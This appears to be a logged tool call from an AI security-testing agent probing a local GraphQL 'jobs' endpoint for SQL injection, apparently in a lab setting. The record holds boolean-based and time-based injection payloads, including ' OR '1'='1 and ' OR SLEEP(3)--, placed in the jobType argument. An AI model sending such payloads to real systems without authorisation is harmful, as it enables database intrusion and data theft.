# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 对比正常/报错/布尔/时间盲注响应差异确认注入点","directly_call_identifier":"sqli_payload_test_jobtype","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32841","concurrent":4,"delay-seconds":0,"https":"auto","keyword":"error","max-body-size":8192,"method":"GET","paths":"/graphql\n/graphql\n/graphql\n/graphql","query-params":"query={jobs(jobType:\"normal\")}\nquery={jobs(jobType:\"' OR '1'='1\")}\nquery={jobs(jobType:\"' AND '1'='2\")}\nquery={jobs(jobType:\"' OR SLEEP(3)-- \")}","redirect-times":3,"timeout":15},"identifier":"sqli_payload_test_jobtype","next_movements":[{"id":"enum_query_args","op":"done"}]}
```

